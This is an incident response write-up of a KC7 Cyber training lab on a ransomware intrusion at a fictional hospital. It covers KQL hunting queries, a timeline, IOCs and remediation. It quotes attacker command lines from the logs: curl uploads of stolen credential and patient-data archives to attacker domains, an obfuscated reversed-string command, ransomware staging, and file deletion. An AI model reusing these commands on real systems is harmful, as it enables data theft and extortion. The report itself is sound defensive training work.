# SOC Incident Investigation Report: JoJo's Hospital Double-Extortion Ransomware Intrusion

**Author:** Nikhil Nagarajan  
**Incident Type:** Malvertising, Initial Access Broker Compromise (SharkFin7), Cobalt Strike C2, Double-Extortion Ransomware (LockByte), and Patient Data Exfiltration  
**Affected Organization:** JoJo's Hospital (`jojoshospital[.]org`), Lexington, Kentucky  
**Primary Scope:** Senior IT Administrator Anthony Davis (`andavis` / `AMFB-MACHINE` / `10.10.0[.]1`); 23 lure downloads (`Raisin_Kane_Promo_Offer.docx`); 321 encrypted user accounts (6,420 files)  
**Platform & Query Language:** KC7 Cyber (Azure Data Explorer / KQL)  
**Status:** Complete

## 1. Executive Summary

JoJo's Hospital suffered a double-extortion ransomware attack attributed to the LockByte group, encrypting 6,420 files across 321 user accounts and triggering a 72-hour extortion demand sent to both hospital leadership and patients.

Log correlation across `FileCreationEvents`, `ProcessEvents`, `OutboundNetworkEvents`, `InboundNetworkEvents`, `PassiveDns`, and `AuthenticationEvents` revealed a two-stage intrusion spanning 48 days. Beginning May 1, 2024, an Initial Access Broker (attributed post-investigation to SharkFin7) ran a malvertising campaign impersonating Raising Cane's (`raisinkanes[.]com`) that led 23 employees to download a trojanized Word document (`Raisin_Kane_Promo_Offer.docx`) dropping `cobaltstrike.exe`. After Senior IT Administrator Anthony Davis (`andavis`, `AMFB-MACHINE`) executed the lure on May 14, the broker deployed `advanced-ip-scanner.exe`, staged `network_diagrams.pdf` and `credentials.txt` into `important_network_info.zip`, and exfiltrated the archive to `nothing-to-see-here[.]net` on May 16. Four days later, LockByte infrastructure (`203.0.113[.]1` / `203.0.113[.]2`) authenticated to `MAIL-SERVER01` as `andavis`, profiled internal patient record paths, and on June 17 staged `spread_ransomware.exe` on a network share, exfiltrated three archives of patient records to `secure-health-access[.]com`, deleted local staging files, and dropped the ransom note `We_Have_Your_Data_Pay_Up.txt`.

## 2. Attack Timeline & MITRE ATT&CK Mapping

| Timestamp (UTC) | Stage | MITRE ATT&CK | Source Table | Event Summary |
| :--- | :--- | :--- | :--- | :--- |
| 2024-05-01 09:56:50 | Initial Access (Malvertising) | T1189 (Drive-by Compromise); T1204.002 (Malicious File) | OutboundNetworkEvents / FileCreationEvents | First of 23 employees (`evbrowne` on `RQJQ-MACHINE`) redirected via `raisinkanes[.]com` to `nothing-to-see-here[.]net` and downloaded `Raisin_Kane_Promo_Offer.docx` via `chrome.exe`. |
| 2024-05-01 09:57:16 | Execution, C2 & Discovery | T1204.002; T1071.001 (Web Protocols); T1082; T1016; T1049; T1087.001; T1069.001; T1135 | ProcessEvents | `WINWORD.EXE` spawned `C:\ProgramData\cobaltstrike.exe` on `RQJQ-MACHINE`, connecting to `93.238.22[.]122:50050`, followed by privilege/host triage (`systeminfo`, `ipconfig /all`, `netstat -an`, `net user`, `net localgroup administrators`, `net view`). |
| 2024-05-14 12:05:20 | Privileged Target Compromise | T1204.002 (Malicious File) | FileCreationEvents | Senior IT Administrator Anthony Davis (`andavis` on `AMFB-MACHINE` / `10.10.0[.]1`) downloaded `Raisin_Kane_Promo_Offer.docx`. |
| 2024-05-14 12:24:45 | Command & Control | T1071.001 (Application Layer Protocol) | ProcessEvents | `C:\ProgramData\cobaltstrike.exe` executed on `AMFB-MACHINE` and connected to secondary C2 `93.238.22[.]123:50050`. |
| 2024-05-16 10:00:05 | Network Discovery, Collection & IAB Exfiltration | T1046 (Network Service Discovery); T1552.001 (Credentials in Files); T1560.001; T1027 (Obfuscated Commands); T1048.002 (Exfiltration Over Asymmetric Encrypted Non-C2 Protocol) | ProcessEvents | Broker ran `advanced-ip-scanner.exe /silent` on `AMFB-MACHINE`, copied `network_diagrams.pdf` and `credentials.txt`, compressed them into `important_network_info.zip` (using a reversed copy command), and uploaded the archive via `curl -F` to `hxxps://nothing-to-see-here[.]net/upload`. |
| 2024-05-20 00:00:00 | Access Handoff & Account Takeover | T1078 (Valid Accounts) | AuthenticationEvents | LockByte IP `203.0.113[.]1` authenticated to `MAIL-SERVER01` as `andavis` (password hash `a9fbcdd6b449063a2ff822ea7d266402`) using an anomalous `Windows CE / Safari 5.0` User Agent. |
| 2024-05-20 to 2024-06-17 | External Reconnaissance | T1595 (Active Scanning); T1593 (Search Open Websites) | InboundNetworkEvents | `203.0.113[.]1` and `203.0.113[.]2` sent 37 requests to `jojoshospital[.]org` probing security bypass methods and internal patient-record paths (`/internal/patient-database`, `/archive/patient-records`, `/old-patient-data`, `/backup`). |
| 2024-06-17 13:35:12 | Lateral Tool Staging | T1570 (Lateral Tool Transfer) | ProcessEvents | `cmd.exe` on `AMFB-MACHINE` copied `C:\Users\andavis\Downloads\lockbyte_ransomer.exe` to `\\jojos-hospital[.]org\shared\spread_ransomware.exe`. |
| 2024-06-17 14:22:29 | Ingress Tool Transfer | T1105 (Ingress Tool Transfer) | OutboundNetworkEvents | `AMFB-MACHINE` (`10.10.0[.]1`) downloaded `patient_data_exporter.exe` from `hxxps://secure-health-access[.]com/tools/patient_data_exporter.exe`. |
| 2024-06-17 (14:22 to 14:49) | Patient Data Exfiltration & Cleanup | T1039 (Data from Network Shared Drive); T1560.003 (Archive via Custom Method); T1048.002 (Exfiltration Over Asymmetric Encrypted Non-C2 Protocol); T1070.004 (File Deletion) | ProcessEvents | `patient_data_exporter.exe` archived three server repositories (`patient_data_1.zip` to `3.zip`), uploaded them via `curl -T` to `hxxps://secure-health-access[.]com/upload/`, and deleted local zip copies (`del patient_data_*.zip`). |
| 2024-06-17 14:49:02 | Impact (Ransomware & Extortion) | T1486 (Data Encrypted for Impact) | FileCreationEvents | `We_Have_Your_Data_Pay_Up.txt` created in `C:\Users\andavis\Documents\` via `explorer.exe`; total tenant impact reached 6,420 encrypted files across 321 user accounts. |

## 3. Incident Scope & Key Assets Baseline

Initial scoping against `FileCreationEvents` quantified the blast radius across JoJo's Hospital and anchored the investigation to the primary compromised administrator workstation:

```kql
FileCreationEvents
| where filename endswith ".encrypted"
| distinct username
| count
```

```kql
FileCreationEvents
| where filename endswith ".encrypted"
| count
```

- **Tenant Impact:** **321 affected user accounts** and **6,420 encrypted files** carrying the `.encrypted` extension.
- **Extortion Terms:** LockByte issued a **72-hour deadline** to JoJo's Hospital and directly notified patients to maximize extortion pressure (double extortion).

| Subject / Host | Role / Type | Username / IP | Baseline Fingerprint | Relevance to Incident |
| :--- | :--- | :--- | :--- | :--- |
| Anthony Davis (`AMFB-MACHINE`) | Senior IT Administrator (Hired `2022-06-15`) | `andavis` / `10.10.0[.]1` (`anthony_davis@jojoshospital[.]org`) | `Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 5.1; Trident/6.0)` | Primary compromised admin host; executed malvertising lure May 14, sourced IAB credential theft May 16, and ran LockByte ransomware staging, patient exfiltration, and ransom note drop June 17. |
| `evbrowne` (`RQJQ-MACHINE`) | Hospital Staff (Patient Zero) | `evbrowne` | `chrome.exe` / `WINWORD.EXE` | Earliest confirmed download of `Raisin_Kane_Promo_Offer.docx` (`2024-05-01 09:56:50 UTC`); executed `cobaltstrike.exe` (`93.238.22[.]122:50050`) and host-triage commands. |
| 21 Additional Lure Recipients | Hospital Staff (`loortiz`, `mawilliams1`, `rucarbonaro`, `chkim`, `gemattingly`, `wibuck`, `aljean`, `shgossett`, `tibartkowiak`, `brshirley`, `chjolly`, `frwade`, `machambers`, `burochelle`, `yvkibler`, `elrodriguez`, `edcooper`, `bonelson`, `josalstrom`, `felytle`, `anhart`) | 23 total unique downloaders (including `evbrowne` and `andavis`) | `Raisin_Kane_Promo_Offer.docx` | Confirmed malvertising blast radius across 24 total visitors to `raisinkanes[.]com`. |
| `MAIL-SERVER01` & `\\jojos-hospital-server` | Hospital Mail & File Infrastructure | Internal shares: `\\jojos-hospital[.]org\shared\`, `\backup\`, `\\jojos-hospital-server\important_data\` | Corporate mail and patient record storage | `MAIL-SERVER01` accessed by LockByte (`203.0.113[.]1`) on May 20; shared drives abused for ransomware distribution and patient data extraction. |

## 4. Technical Investigation & Log Pivots

### 4.1 Ransom Note Triage & Primary Host Identification

Querying `FileCreationEvents` for the extortion note pinpointed a single host record (`AMFB-MACHINE`), which resolved via `Employees` to Senior IT Administrator Anthony Davis:

```kql
FileCreationEvents
| where filename == "We_Have_Your_Data_Pay_Up.txt"
```

```kql
Employees
| where hostname == "AMFB-MACHINE"
```

- **Ransom Note Artifact (2024-06-17 14:49:02 UTC):** `C:\Users\andavis\Documents\We_Have_Your_Data_Pay_Up.txt` written by `explorer.exe` (SHA256 `97c348e95c8a8aeb8808f76434d73a92bbcb6b4586788365762b22624990b018`).
- **Compromised Privilege Level:** Because `andavis` held Senior IT Administrator privileges, compromise of `AMFB-MACHINE` provided direct access to internal network shares and archived patient databases.

### 4.2 Ransomware Staging, Patient Data Exfiltration & Indicator Removal

Reviewing all 14 `ProcessEvents` on `AMFB-MACHINE` between June 17 and June 18 exposed LockByte's deployment, bulk patient export, HTTPS exfiltration, and cleanup commands:

```kql
ProcessEvents
| where hostname == "AMFB-MACHINE"
| where timestamp between (datetime(2024-06-17) .. datetime(2024-06-18))
| where process_commandline contains "ransomer"
```

```kql
ProcessEvents
| where hostname == "AMFB-MACHINE"
| where timestamp between (datetime(2024-06-17) .. datetime(2024-06-18))
| where process_commandline contains "curl"
```

```kql
OutboundNetworkEvents
| where url has "patient_data_exporter.exe"
```

- **Lateral Ransomware Staging (13:35:12 UTC):** `cmd.exe` (legitimate Windows LOLBin; observed process SHA256 `b29f5d70d4bf72d146b932550b23541b0797f597e24331d47052dad5212925ba`, parent `cmd.exe` SHA256 `614ca7b627533e22aa3e5c3594605dc6fe6f000b0cc2b845ece47ca60673ec7f`) copied the encryptor to a shared network location:

```cmd
cmd.exe /c copy C:\Users\andavis\Downloads\lockbyte_ransomer.exe \\jojos-hospital.org\shared\spread_ransomware.exe
```

- **Tool Ingress (14:22:29 UTC):** `10.10.0[.]1` fetched `hxxps://secure-health-access[.]com/tools/patient_data_exporter.exe` via HTTP GET using Anthony's workstation User Agent (`MSIE 10.0; Windows NT 5.1; Trident/6.0`).
- **Patient Record Extraction (3 Archives):** LockByte targeted active, archived, and legacy patient directories on `\\jojos-hospital-server`:

```cmd
C:\Users\andavis\Downloads\patient_data_exporter.exe /export C:\Users\andavis\Documents\patient_data_1.zip /source \\jojos-hospital-server\important_data\patient_records
C:\Users\andavis\Downloads\patient_data_exporter.exe /export C:\Users\andavis\Documents\patient_data_2.zip /source \\jojos-hospital-server\important_data\archive\patient-records
C:\Users\andavis\Downloads\patient_data_exporter.exe /export C:\Users\andavis\Documents\patient_data_3.zip /source \\jojos-hospital-server\important_data\old-patient-data
```

- **HTTPS Exfiltration & Anti-Forensics:** All three archives were uploaded via `curl -T` to `secure-health-access[.]com`, followed by immediate deletion of local staging files:

```cmd
cmd.exe /c curl -T C:\Users\andavis\Documents\patient_data_1.zip https://secure-health-access.com/upload/patient_data_1.zip
cmd.exe /c curl -T C:\Users\andavis\Documents\patient_data_2.zip https://secure-health-access.com/upload/patient_data_2.zip
cmd.exe /c curl -T C:\Users\andavis\Documents\patient_data_3.zip https://secure-health-access.com/upload/patient_data_3.zip
cmd.exe /c del C:\Users\andavis\Documents\patient_data_*.zip
```

### 4.3 LockByte Infrastructure, Recon & Mailbox Takeover

Pivoting from `secure-health-access[.]com` in `PassiveDns` expanded LockByte's external footprint to two IPs and a second domain, exposing pre-encryption recon and an earlier email account compromise:

```kql
PassiveDns
| where domain == "secure-health-access.com"
```

```kql
PassiveDns
| where ip in ("203.0.113.1","203.0.113.2")
| distinct domain
```

```kql
InboundNetworkEvents
| where src_ip in ("203.0.113.1","203.0.113.2")
```

```kql
AuthenticationEvents
| where src_ip in ("203.0.113.1","203.0.113.2")
```

- **Linked Infrastructure:** `203.0.113[.]1` and `203.0.113[.]2` resolved to both `secure-health-access[.]com` and `emr-help[.]net`.
- **Targeted Web Recon (37 Requests):** Inbound traffic from `203.0.113[.]1` and `203.0.113[.]2` against `jojoshospital[.]org` searched for security bypass techniques (`how+to+bypass+security+JoJo%27s+Hospital`) and enumerated patient storage endpoints (`/internal/patient-database`, `/internal/export-patient-data`, `/archive/patient-records`, `/old-patient-data`, `/internal/patient-records/backup`).
- **Unauthorized Mail Access (2024-05-20 00:00:00 UTC):** `203.0.113[.]1` achieved a `Successful Login` on `MAIL-SERVER01` as `andavis` (password hash `a9fbcdd6b449063a2ff822ea7d266402`) using an anomalous User Agent (`Mozilla/5.0 (Windows; U; Windows CE) AppleWebKit/535.46.3 (KHTML, like Gecko) Version/5.0 Safari/535.46.3`), confirming external credential takeover nearly one month prior to encryption.

### 4.4 Root Cause: Malvertising Campaign & Initial Access Broker (SharkFin7)

Tracing how Anthony Davis's credentials were compromised prior to May 20 led back to a malvertising campaign impersonating Raising Cane's (`raisinkanes[.]com` and `freerainsingkanes[.]net`):

```kql
OutboundNetworkEvents
| where url contains "raisinkanes.com"
```

```kql
OutboundNetworkEvents
| where url contains "totally-legit-domain.com" or url contains "nothing-to-see-here.net"
```

```kql
FileCreationEvents
| where filename == "Raisin_Kane_Promo_Offer.docx"
```

```kql
ProcessEvents
| where hostname == "RQJQ-MACHINE"
| where timestamp between (datetime(2024-05-01) .. datetime(2024-05-02))
| where process_commandline contains "Raisin_Kane_Promo_Offer.docx"
```

- **Malvertising Redirect Chain:** 24 unique employees generated 26 requests to `raisinkanes[.]com`, which redirected traffic to `nothing-to-see-here[.]net` and `totally-legit-domain[.]com` hosting `Raisin_Kane_Promo_Offer.docx`, `Raisin_Kane_Free_Meal_Voucher.pdf`, and `tools/advanced-ip-scanner.exe`.
- **Patient Zero Execution (2024-05-01):** 23 employees downloaded `Raisin_Kane_Promo_Offer.docx`, starting with `evbrowne` on `RQJQ-MACHINE` at `09:56:50 UTC` (SHA256 `bd886046266b909a8ca5f19f16e5606baf73194a70632c81fdc44ef39ba29712`). At `09:57:16 UTC`, `WINWORD.EXE` opened the document and spawned `C:\ProgramData\cobaltstrike.exe`, which connected via `cmd.exe` to `93.238.22[.]122:50050`.
- **Privilege Triage on `RQJQ-MACHINE`:** Immediately after C2 check-in, the broker ran six host and account discovery commands (`systeminfo`, `ipconfig /all`, `netstat -an`, `net user`, `net localgroup administrators`, `net view`). While these are native Windows utilities, running them directly behind a Cobalt Strike beacon reflects malicious privilege triage; lacking IT admin access on `RQJQ-MACHINE`, the broker held off on lateral expansion until landing on a privileged endpoint.

### 4.5 Privileged Host Discovery, Obfuscated Staging & Broker Exfiltration

On May 14, 2024, Senior IT Administrator Anthony Davis (`AMFB-MACHINE`) downloaded the same malvertising payload, giving the Initial Access Broker administrative footing:

- **Cobalt Strike Check-In (2024-05-14):** `Raisin_Kane_Promo_Offer.docx` was written at `12:05:20 UTC`; at `12:24:45 UTC`, `C:\ProgramData\cobaltstrike.exe --connect 93.238.22[.]123:50050` established C2 to the broker's secondary IP.
- **Internal Network Scanning (2024-05-16 10:00:05 UTC):** `cmd.exe` executed `C:\Users\andavis\Downloads\advanced-ip-scanner.exe /silent` (SHA256 `1fe07fa09329574eb3d873c458a3625055d49b567e204992099430feee4b9086`) to map hospital infrastructure.
- **Credential & Topology Theft (2024-05-16):** The broker copied `network_diagrams.pdf` and `credentials.txt` to `\\jojos-hospital[.]org\backup\`, compressed them into `important_network_info.zip`, ran a reversed-string PowerShell copy command, and exfiltrated the archive to `nothing-to-see-here[.]net`:

```powershell
cmd.exe /c copy C:\Users\andavis\Documents\network_diagrams.pdf \\jojos-hospital.org\backup\network_diagrams.pdf
cmd.exe /c copy C:\Users\andavis\Documents\credentials.txt \\jojos-hospital.org\backup\credentials.txt
cmd.exe /c powershell Compress-Archive -Path C:\Users\andavis\Documents\network_diagrams.pdf, C:\Users\andavis\Documents\credentials.txt -DestinationPath C:\Users\andavis\Desktop\important_network_info.zip
( 'piz.ofni_krowten_tnatropmi\potkseD\sivadna\sresU\:C piz.ofni_krowten_tnatropmi\derahs\tnemtrapedti\gro.latipsohsojoj\\ ypoc c/ exe.dmc' -split '' | %{$_[0]}) -join ''
cmd.exe /c curl -F "file=@C:\Users\andavis\Desktop\important_network_info.zip" https://nothing-to-see-here.net/upload
```

- **Decoded Obfuscated Command:** Reversing the string yields `cmd.exe /c copy \\jojoshospital.org\itdepartment\shared\important_network_info.zip C:\Users\andavis\Desktop\important_network_info.zip` (note: both hyphenated `jojos-hospital[.]org` and non-hyphenated `jojoshospital[.]org` internal share paths appear verbatim in the telemetry).
- **Two-Group Attribution (IAB Handoff):** Post-investigation threat intelligence (module completion summary) confirmed that **SharkFin7** conducted the May 1 to May 16 malvertising and Cobalt Strike intrusion and subsequently sold or transferred access to **LockByte**, explaining the 4-day gap before LockByte logged into `MAIL-SERVER01` from separate infrastructure (`203.0.113[.]1`) on May 20.

## 5. Indicators of Compromise (IOCs)

| Type | Value (Defanged) | Context |
| :--- | :--- | :--- |
| Domain | `raisinkanes[.]com` | Malvertising typosquat redirector (26 requests / 24 employees) |
| Domain | `freerainsingkanes[.]net` | Secondary malvertising redirector |
| Domain | `nothing-to-see-here[.]net` | SharkFin7 payload hosting (`Raisin_Kane_Promo_Offer.docx`, `advanced-ip-scanner.exe`) and exfil endpoint (`/upload`) |
| Domain | `totally-legit-domain[.]com` | SharkFin7 payload hosting domain (`Raisin_Kane_Free_Meal_Voucher.pdf`) |
| Domain | `secure-health-access[.]com` | LockByte tool hosting (`patient_data_exporter.exe`) and patient data exfil endpoint (`/upload/`) |
| Domain | `emr-help[.]net` | Secondary LockByte domain resolved via `PassiveDns` (`203.0.113[.]1/.2`) |
| IPv4 | `93.238.22[.]122:50050` | SharkFin7 Cobalt Strike C2 contacted by `RQJQ-MACHINE` (`evbrowne`) |
| IPv4 | `93.238.22[.]123:50050` | SharkFin7 Cobalt Strike C2 contacted by `AMFB-MACHINE` (`andavis`) |
| IPv4 | `203.0.113[.]1` | LockByte recon and `MAIL-SERVER01` takeover IP (`andavis` login on May 20) |
| IPv4 | `203.0.113[.]2` | LockByte recon IP associated with `secure-health-access[.]com` and `emr-help[.]net` |
| File Hash (SHA256) | `bd886046266b909a8ca5f19f16e5606baf73194a70632c81fdc44ef39ba29712` | `Raisin_Kane_Promo_Offer.docx` (malicious Word lure) |
| File Hash (SHA256) | `1fe07fa09329574eb3d873c458a3625055d49b567e204992099430feee4b9086` | `advanced-ip-scanner.exe` executed on `AMFB-MACHINE` |
| File Hash (SHA256) | `97c348e95c8a8aeb8808f76434d73a92bbcb6b4586788365762b22624990b018` | `We_Have_Your_Data_Pay_Up.txt` (LockByte ransom note) |
| File Artifact | `C:\ProgramData\cobaltstrike.exe`; `lockbyte_ransomer.exe`; `\\jojos-hospital[.]org\shared\spread_ransomware.exe`; `patient_data_exporter.exe` | Dropped C2 beacon, ransomware staging binary, and custom data exporter |
| Credential Artifact | `a9fbcdd6b449063a2ff822ea7d266402` | Compromised `andavis` password hash used on `MAIL-SERVER01` (rotate immediately) |

> **Note:** Legitimate Windows `cmd.exe` process hashes recorded in Section 4.2 telemetry are intentionally excluded from the IOC blocklist above; monitor malicious command-line arguments rather than blocking native system binaries by hash.

## 6. Containment, Eradication & Recovery Recommendations

The response and compliance steps below align with the [CISA #StopRansomware Guide](https://www.cisa.gov/stopransomware/ransomware-guide), [NIST SP 800-61r3](https://nvlpubs.nist.gov/nistpubs/SpecialPublications/NIST.SP.800-61r3.pdf), [Microsoft Incident Response Playbooks](https://learn.microsoft.com/en-us/security/operations/incident-response-playbooks), and the [HHS HIPAA Breach Notification Rule (45 CFR 164.400-414)](https://www.hhs.gov/hipaa/for-professionals/breach-notification/index.html).

### 6.1 Immediate Containment

- **Isolate Compromised & Lure-Exposed Hosts:** Network-isolate `AMFB-MACHINE` (`10.10.0[.]1`), `RQJQ-MACHINE`, all 21 remaining workstations that downloaded `Raisin_Kane_Promo_Offer.docx`, and impacted file shares (`\\jojos-hospital[.]org\shared\`, `\\jojos-hospital-server\important_data\`) to halt lateral propagation and active Cobalt Strike beacons.
- **Disable Admin Access & Rotate Domain Credentials:** Disable `andavis`, revoke all active sessions and Kerberos tickets across `MAIL-SERVER01` and domain controllers, and execute a double KRBTGT reset if domain-admin compromise is confirmed from `credentials.txt`.
- **Block Dual-Actor Infrastructure:** Block C2 ports/IPs (`93.238.22[.]122:50050`, `93.238.22[.]123:50050`, `203.0.113[.]1`, `203.0.113[.]2`) and DNS-sinkhole all six attacker domains (`raisinkanes[.]com`, `freerainsingkanes[.]net`, `nothing-to-see-here[.]net`, `totally-legit-domain[.]com`, `secure-health-access[.]com`, `emr-help[.]net`) at the firewall and web proxy.

### 6.2 Eradication & Forensic Preservation

- **Preserve Evidence Before Re-Imaging:** Capture memory dumps, disk images, and full ADX log exports from `AMFB-MACHINE`, `RQJQ-MACHINE`, and `MAIL-SERVER01` for law enforcement (FBI/CISA) and cyber-insurance review before wiping hosts.
- **Remove Staged Binaries & Rebuild Hosts:** Purge `spread_ransomware.exe`, `lockbyte_ransomer.exe`, `patient_data_exporter.exe`, `cobaltstrike.exe`, `advanced-ip-scanner.exe`, and `Raisin_Kane_Promo_Offer.docx` from shared drives and endpoints, and re-image confirmed Cobalt Strike and ransomware hosts from clean gold images.
- **Audit Plaintext Credential Exposure:** Inspect the exact contents of `credentials.txt` and `network_diagrams.pdf` exfiltrated on May 16 and rotate every password, service account, VPN key, and shared secret listed inside.

### 6.3 Healthcare Recovery & Regulatory Compliance (HIPAA)

- **Restore From Immutable Backups:** Recover encrypted systems (321 affected user profiles, 6,420 files) from verified offline or immutable backups dated prior to May 1, 2024 (or validate clean backups taken before June 17 encryption after confirming zero Cobalt Strike persistence).
- **HIPAA Breach Notification & Patient Support:** Because Protected Health Information (PHI) across three server directories (`patient_records`, `archive\patient-records`, `old-patient-data`) was exfiltrated via `curl -T`, engage legal counsel to initiate mandatory breach notifications to affected patients, HHS Office for Civil Rights (OCR), and local media (if 500 or more individuals are impacted) within the 60-day HIPAA window, and advise against paying the ransom per CISA/FBI guidance.

### 6.4 Long-Term Hardening & Governance

- **Eliminate Plaintext Credential Storage & Enforce Privileged Access Tiers:** Replace plaintext files such as `credentials.txt` with an enterprise Privileged Access Management (PAM) vault, enforce separate non-browsing accounts for IT Administrators (so web malvertising never runs under admin context), and require phishing-resistant MFA on `MAIL-SERVER01` and remote access.
- **Block Malvertising & Office Child Processes:** Deploy DNS filtering and browser ad-blocking on corporate endpoints, block Internet-originating Office macros (Mark of the Web), and enable Attack Surface Reduction (ASR) rules blocking `WINWORD.EXE` from spawning executables such as `cobaltstrike.exe` or `cmd.exe`.
- **Detection Engineering & Network Segmentation:** Alert on outbound connections to uncommon ports (`TCP/50050`), unauthorized `curl -T` / `curl -F` uploads to uncategorized domains, obfuscated PowerShell strings, and anomalous legacy User Agents (`Windows CE / Safari 5.0`), while segmenting patient-record servers from standard user workstations.

## 7. Investigation Limitations & Follow-Up Queries

Because the lab environment was closed before secondary scoping sweeps were exported, the following production checks remain to close telemetry gaps:

- **Remaining 21 Lure Downloaders (Blast Radius Triage):** `Raisin_Kane_Promo_Offer.docx` was written across 23 user accounts, but Cobalt Strike execution was verified only on `RQJQ-MACHINE` (`evbrowne`) and `AMFB-MACHINE` (`andavis`). Sweep all 23 accounts for `cobaltstrike.exe` execution or C2 beacons:

```kql
ProcessEvents
| where process_commandline contains "cobaltstrike" or process_commandline contains "93.238.22"
| distinct hostname, username
```

- **PDF Lure (`Raisin_Kane_Free_Meal_Voucher.pdf`) Execution Check:** Confirm whether any employee who clicked the PDF redirects on `nothing-to-see-here[.]net` or `totally-legit-domain[.]com` downloaded or executed secondary payloads:

```kql
FileCreationEvents
| where filename contains "Raisin_Kane_Free_Meal_Voucher"
| distinct hostname, username
```

- **Exact Intra-Day Timestamps & Encryption Scope:** Individual UTC timestamps for the May 16 staging/exfiltration commands, the June 17 `patient_data_exporter.exe` and `curl -T` commands, and the exact encryption execution window (`spread_ransomware.exe`) were observed chronologically but not individually exported prior to lab closure. In production, export all rows for those windows and verify `AuthenticationEvents` for lateral logins from `AMFB-MACHINE` across internal servers.
